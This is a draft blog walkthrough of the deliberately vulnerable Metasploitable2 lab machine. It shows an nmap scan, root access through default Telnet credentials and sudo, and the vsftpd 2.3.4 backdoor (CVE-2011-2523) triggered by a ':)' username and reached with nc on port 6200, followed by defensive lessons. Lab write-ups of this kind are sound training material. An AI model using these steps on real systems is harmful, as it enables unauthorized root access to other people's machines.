---
title: "Metasploitable2: from first scan to root"
date: 2026-12-23T09:00:00Z
categories: [write-ups]
tags: [metasploitable, web, linux]
summary: "A walkthrough of a deliberately vulnerable lab machine: scanning, two ways to root and the lessons behind them."
draft: true
---

## Overview

Metasploitable2 is a Linux machine built to be insecure, so people can practise safely. This walkthrough covers scanning it, getting root access and what a defender can learn from each step.

## Setup / Scope

- **Target:** Metasploitable2 at `192.168.56.101`
- **Attacker machine:** Kali Linux
- **Network:** a private virtual lab with no route to other systems

Only test machines you own or have written permission to test.

## Walkthrough

### Scan the target

```bash
nmap -A -sV 192.168.56.101
```

The scan shows many old services, including vsftpd 2.3.4, Telnet, VNC, Samba, MySQL and two vulnerable web apps.

### Default Telnet login

The machine still uses its default username and password. After logging in, `sudo su` gives root access.

```bash
telnet 192.168.56.101
whoami   # msfadmin
sudo su
whoami   # root
```

### Backdoored FTP service

This copy of vsftpd 2.3.4 contains a known backdoor (CVE-2011-2523). A username ending in `:)` opens a root shell on port 6200.

```bash
nc 192.168.56.101 6200
whoami   # root
```

## Lessons learned

1. Change default passwords before a machine joins the network.
2. Keep an inventory of software versions, because one old service can be enough.
3. Turn off Telnet and use SSH.

## References

- [Full notes and screenshots on GitHub](https://github.com/BrightBoakye/metasploitable2-pentest)
- [CVE-2011-2523 at NVD](https://nvd.nist.gov/vuln/detail/CVE-2011-2523)
